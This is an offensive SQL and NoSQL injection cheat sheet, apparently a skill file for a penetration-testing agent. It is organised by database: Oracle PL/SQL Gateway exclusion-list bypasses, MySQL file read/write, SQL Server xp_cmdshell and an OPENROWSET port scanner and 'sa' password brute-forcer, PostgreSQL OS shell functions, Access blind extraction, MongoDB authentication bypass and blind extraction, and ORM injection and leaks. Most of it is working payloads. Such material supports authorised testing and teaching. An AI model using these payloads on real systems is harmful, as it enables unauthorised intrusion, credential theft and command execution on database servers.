# DBMS-Specific Notes

### Oracle (queries)

Every `SELECT` needs a `FROM` before 23ai (`FROM dual` works on all); concatenation is `||`. Version:
`SELECT banner FROM v$version`. Tables: `SELECT table_name FROM all_tables`;
columns: `SELECT column_name FROM all_tab_columns WHERE table_name='<TABLE>'`
(unquoted names are stored upper case).
```sql
' UNION SELECT banner,NULL FROM v$version--
```

### Oracle (PL/SQL Gateway)

Recognizable URL shapes: `/pls/<DAD>/...`, `/<DAD>/owa`, `/<DAD>/plsql`,
or any extensionless URL of the form `package.procedure`. Confirm the
gateway is live with the NULL test:
```
/pls/dad/null          → 200 OK expected
/pls/dad/nosuchproc    → 404 expected
```
Older gateways let you call dangerous built-in packages directly:
```
/pls/dad/OWA_UTIL.CELLSPRINT?P_THEQUERY=SELECT+USERNAME+FROM+ALL_USERS
/pls/dad/HTP.PRINT?CBUF=<script>alert('XSS')</script>
```
Oracle's Exclusion List blocks `SYS.*`/`DBMS_*`/`HTP.*`/`OWA*` by name —
but has been bypassed: hex-encoded
newline/space/tab before the package name (`%0ASYS...`, `%20SYS...`,
`%09SYS...`), a PL/SQL label prefix (`<<LBL>>SYS.PACKAGE.PROC`), double
quotes around the schema name, character-set translation quirks
(`0xFF`/`0xAF` → uppercase `Y`), a leading backslash (`%5CSYS...`), and
the most involved method — inject through an unlisted zero-parameter
procedure's own bind variable to append arbitrary PL/SQL (close parens,
comment the rest, then smuggle `execute immediate :1` with your real SQL
as the "extra" parameter value):
```
/pls/dad/orasso.home?);execute%20immediate%20:1;--=select%201%20from%20dual
```
For custom (non-default) PL/SQL apps, standard single-quote/concatenation
probing applies same as any SQLi target:
```
/pls/bookstore/books.search?author=DICK'ENS       → error/404 = candidate
/pls/bookstore/books.search?author=DICK'||'ENS    → same result as clean input = confirmed
```

### MySQL / MariaDB

Version gates functionality: `UNION` needs ≥4.0, subqueries ≥4.1, stored
procs/`INFORMATION_SCHEMA` ≥5.0 — pre-4.0 targets are blind/time-based
only. Comment-fingerprint trick (`/*! ... */` is MySQL-only, ignored as a
normal comment by every other DBMS):
```sql
1 /*! and 1=0 */
1 /*!40110 and 1=0*/     -- version-gated: only applies if MySQL >= 4.1.10
```
Version/user/DB enumeration: `@@version`/`VERSION()`, `USER()` vs
`CURRENT_USER()` (differ for anonymous connections and
SECURITY DEFINER procs), `DATABASE()`. `INFORMATION_SCHEMA` (5.0+) enumerates
schemas/tables/columns/privileges directly once accessible. File
read/write needs the `FILE` privilege **and** a permissive `secure_file_priv`:
check `SELECT @@secure_file_priv` — a directory restricts both `INTO OUTFILE/DUMPFILE` and
`LOAD_FILE` to that directory, an empty string is unrestricted, `NULL` disables them (the
default on current packages is a directory such as `/var/lib/mysql-files/`). `INTO OUTFILE`
never overwrites an existing file, and `LOAD_FILE` needs a full path, a file readable by the
server OS user and smaller than `max_allowed_packet`. Filenames must be literal strings (no expressions, so
hex-encode quotes: `0x2f746d702f78`):
```sql
SELECT * FROM t INTO OUTFILE '/tmp/file'
SELECT LOAD_FILE('/etc/hostname')
```
Blind primitives: `LENGTH()`, `SUBSTRING()`, `BENCHMARK(n, action)` or
`SLEEP(n)` (5.0+) for timing.

### SQL Server

Comment `--`, statement separator `;` (stacked queries generally work
here, unlike MySQL). High-value procs: `xp_cmdshell` (OS command exec,
`sysadmin`-only, disabled by default since 2005 — but re-enablable via
`sp_configure` if you have `sysadmin`, or reconstructible via
`sp_OACreate`/`sp_OAMethod` if disabled by `sp_dropextendedproc`),
`xp_regread`/`xp_regwrite` (registry), `sp_makewebtask` (deprecated,
writes query output to a browsable file), `xp_sendmail`.
```sql
exec master.dbo.xp_cmdshell 'dir c:\inetpub > c:\inetpub\wwwroot\test.txt'--
```
Error-based info leak via type coercion:
```sql
?boardID=2&itemnum=1%20AND%201=CONVERT(int,%20db_name())
```
**OPENROWSET as a port scanner/credential brute-forcer** — attempts a
linked-server connection to an arbitrary host:port, timing/error behavior
reveals port state, and looping it with a wordlist brute-forces `sa`:
```sql
select * from OPENROWSET('SQLOLEDB','uid=sa;pwd=foobar;Network=DBMSSOCN;Address=x.y.w.z,p;timeout=5','select 1')--
-- closed port: "SQL Server does not exist or access denied"
-- open port: "General network error" or a provider error, or immediate response vs timeout
select * from OPENROWSET('SQLOLEDB','';'sa';'<pwd_candidate>','select 1;waitfor delay ''0:0:5'' ')
-- correct password → 5s delay; wrong → fails immediately
```
(`OPENROWSET` enabled by default on SQL Server 2000, admin-restricted on
2005+.) Time-based blind uses `waitfor delay '0:0:5'`; if `waitfor` is
filtered, any CPU-burning loop substitutes. Header-based injection points
worth checking specifically on this stack: `Referer` and `User-Agent`
values inserted into logging queries.

### PostgreSQL

Multi-statement injection generally works via the PHP connector (`;`
separator). Fingerprint via the `::` cast operator (`?id=1 AND 1::int=1`)
or `version()`. Blind primitives: `LENGTH()`, `SUBSTR()`, `chr()`
concatenation to build strings without quotes (`chr(114)||chr(111)...`),
`pg_sleep(n)` (8.2+) for timing. File I/O runs as the `postgres` OS user and
is privilege-gated, not directory-gated: `pg_read_file()`
(8.1+) and server-side `COPY ... FROM/TO '/path'` need superuser or membership in
`pg_read_server_files` / `pg_write_server_files` (11+; EXECUTE on the function can also be
granted to a role), and then read **any file the server process can read**, not just the data
directory. `COPY ... PROGRAM` (9.3+) needs superuser or `pg_execute_server_program`. A
non-superuser injection that gets `permission denied` has not hit a bug; check
`SELECT current_setting('is_superuser')` and `pg_has_role(current_user,'pg_read_server_files','member')`
before escalating the claim. Large-object functions (`lo_import`/`lo_export`) are similarly
superuser-gated server-side.
**Shell access via untrusted procedural languages**:
```sql
-- PL/Python (untrusted, uncontrolled OS access if enabled)
CREATE FUNCTION proxyshell(text) RETURNS text AS 'import os; return os.popen(args[0]).read()' LANGUAGE plpythonu;
SELECT proxyshell('whoami');
-- PL/Perl — must be the untrusted variant (plperlu) specifically, trusted plperl blocks OS calls
CREATE FUNCTION proxyshell(text) RETURNS text AS 'open(FD,"$_[0] |");return join("",<FD>);' LANGUAGE plperlu;
```
Check whether the untrusted language is already enabled
(`SELECT count(*) FROM pg_language WHERE lanname='plpythonu'`) before
trying to `CREATE LANGUAGE` it yourself.

### MS Access (Jet/ACE)

No comments (`--`/`/*`/`#` don't truncate), no stacked queries, no
`LIMIT`, no `SLEEP`/`BENCHMARK`. Truncate a query instead with a null
byte (`%00`) or, if the web server itself mangles null bytes,
`0x16`/`%16`:
```
?user=admin'%00&pass=foo
```
`TOP`/`LAST` substitute for `LIMIT`. Useful functions: `ASC`/`CHR`
(char↔ASCII), `LEN`, `IIF(cond,'a','b')`, `MID(str,start,len)`.
**Column enumeration via error messages**:
```
' GROUP BY Id%00
```
(each retry reveals the next column name in the error text). Schema
tables (`MSysObjects`, `MSysACEs`, `MSysAccessXML`) are usually locked
down on modern installs but worth a try:
```
' UNION SELECT Name FROM MSysObjects WHERE Type = 1%00
```
If the `.mdb` file itself sits inside the webroot, it's directly
downloadable — check for this independent of any injection.
**Blind injection** with no native `SLEEP`, combining `IIF`+`MID`+`LAST`+
`TOP` to pick a single character out of a single row, forcing a type-error
signal (numeric-vs-string) as the true/false oracle since there's no
timing primitive:
```
?id=IIF((select MID(LAST(username),1,1) from (select TOP 10 username from users))='a',0,'no')
```

### NoSQL (MongoDB)

Injection means supplying **operators** where the app expected a literal value, or breaking out of a string the app concatenates into a `$where` JavaScript expression or into the JSON text of the query.

**Operator injection** — the app expects a scalar (`{"username": "bob"}`) but the query builder passes through whatever structure the client sent; supplying an object instead of a scalar smuggles in a MongoDB operator:
```json
{"username": "bob", "password": {"$gt": ""}}
{"username": "bob", "password": {"$regex": "^a"}}
```
`$where` accepts raw JavaScript: unsanitized input reaching it is code execution inside the DB.
```
db.myCollection.find({ active: true, $where: function() { return obj.credits - obj.debits < $userInput; } });
```

**`$where` string breakout** (a filter or lookup value inside `this.category == '<input>'`; URL-encode `&` and `+` in a query string): `'` alone gives a JavaScript error and `Gifts'+'` answers like `Gifts`; then compare `Gifts' && 0 && 'x` (nothing) with `Gifts' && 1 && 'x` (as before). `Gifts'||1||'` returns every document, hidden ones included (the `OR 1=1` caution applies: the same value may reach a write).

**`$where` blind extraction**: the same breakout on a lookup by name reads that document's fields: `<USER>' && this.password.length < 30 && 'a'=='a`, then `<USER>' && this.password[0]=='a' && 'a'=='a` per position.

**Unknown field names**: at the top level of a login or lookup body, beside a fixed user name and an operator that matches (`"password": {"$ne": "x"}`), add a key `"$where": "0"`, then `"$where": "1"`; different answers mean it is evaluated. Read names a character at a time with `"$where": "Object.keys(this)[1].match('^.{0}a.*')"` (index 0 is `_id`; raise both numbers), then test the field found (a reset or API token) with `this.<field>.match(...)`. Prove on your own test account; another account's password or token is used only behind `cred-use`.

**Authentication bypass**:
```json
{"username": "admin", "password": {"$ne": null}}
{"username": {"$ne": null}, "password": {"$ne": null}}
```

**Blind extraction** — where no error/operator-injection-shaped response is returned, use `$regex` to test the target field character-by-character. First determine **length** (bisect using `{"$regex": "^.{N}$"}` against increasing `N`), then determine content by iterating each position against the alphabet:
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^b"}}
```
(Same inference shape as blind SQLi, via `$regex` instead of `SUBSTRING`/`SLEEP`.)

**Delivery formats** — a framework may parse one format into operator-shaped objects while leaving another as a literal string:
```
POST JSON body:       {"password": {"$ne": null}}
POST urlencoded body: password[$ne]=1   (PHP-style bracket syntax coerces into a nested array/operator server-side)
GET query string:     ?password[$ne]=1
```
Test all three independently; a WAF tuned for one shape misses the others. Filters tuned for SQL metacharacters (`'`, `--`, `UNION`) also miss a JSON body of alphanumeric keys and operator names.

Special chars that trigger a DB error if unsanitized (useful discovery
signal even before trying full operator injection): `' " \ ; { }`.
Reserved-operator-as-language-variable-name confusion is a second, independent path — PHP treats `$where` as a valid variable name, so if user input can set a `$where`-named parameter (e.g. via HTTP Parameter Pollution), it can override the query operator directly even when the *normal* input path is properly parameterized.

### ORM Injection (Hibernate/Sequelize/Laravel/etc.)

Identify the ORM, then check whether it uses positional/named parameters or string-concatenates user input into the generated query:
```java
// vulnerable — string concatenation defeats the ORM's own protection
session.createQuery("from Orders as orders where orders.id = " + currentOrder.getId()).list();
// safe pattern — positional parameter
session.createQuery("from Orders as orders where orders.id = ?").setString(0, id).list();
```
Even correctly-parameterized usage is exploitable if the ORM *library itself* has a known CVE (Sequelize npm library, Hibernate bypasses, Laravel Query Builder 2019 advisory) — check the ORM's version against known injection CVEs, not just the app's usage pattern: a pinned ORM/library version goes to the `cve` helper (`cve-research`) via the handler, other roles hand it back as `component=<lib>@<ver>`. DBMS-specific payload triggers for confirming a suspected ORM-layer bypass:
```
MySQL:      abc\' INTO OUTFILE --
PostgreSQL: $$='$$=chr(61) || chr(0x27) and 1=pg_sleep(2) || version()'
Oracle:     NVL(TO_CHAR(DBMS_XMLGEN.getxml('select 1 where 1337>1')),'1')!='1'
MS SQL:     1<LEN(%C2%A0(select%C2%A0top%C2%A01%C2%A0name%C2%A0from%C2%A0users))
```
(`%C2%A0` is a non-breaking space the ORM's tokenizer does not treat as whitespace but SQL Server does; the encoding/normalisation method for finding such pairs is `skill_ref('web-injection-other', 'unicode-parser-differentials')`.)

### ORM Leak

Not broken parameterization: the ORM's own *legitimate* filter API exposed to client-controlled filter parameters, letting an attacker traverse relations or infer data.

**Django (Python) — query filter / relational filtering**: a client-controlled filter parameter can reach across a foreign-key relationship via double-underscore lookup syntax — if a view builds a filter directly from request input, an attacker can pivot through *any* related model reachable from the queried one:
```python
# view builds: Model.objects.filter(**{request.GET['field']: request.GET['value']})
?field=user__password&value=  # traverses from the queried model to a related User's password field
```
**Error-based leak (ReDoS-flavored)**: some ORM filter backends compile a user-influenceable lookup into a regex-based query (`__regex`/`__iregex` lookups) — a crafted regex can trigger the catastrophic-backtracking DoS covered in `web-injection-other`'s ReDoS section, reached through the ORM's query layer.

**Prisma (Node.js) — relational filtering**: Prisma's nested `where` objects allow the same relation-traversal pattern as Django when a client-supplied filter object is passed through with insufficient allow-listing:
```json
{"where": {"author": {"resetToken": {"not": null}}}}
```

**Ransack (Ruby)**: Ransack's default configuration exposes *every* model attribute and association as a searchable/sortable parameter unless the model explicitly overrides `ransackable_attributes`/`ransackable_associations` — unreviewed Ransack integrations are very often exploitable through documented, intended search-parameter syntax:
```
?q[user_password_digest_cont]=x
```

### Client-Side (Web SQL Database)

Deprecated but still found: JS builds SQLite-syntax queries via `openDatabase()` / `transaction()` / `executeSql()`:
```javascript
var userId = document.location.hash.substring(1,);  // from URL fragment, e.g. #15
db.transaction(function(t){ t.executeSql('SELECT * FROM users WHERE user = ' + userId); });
```
```
URL fragment: #15 OR 1=1     → dumps all users' rows client-side
```
Grep client-side JS for those three calls; standard SQLite injection syntax applies.
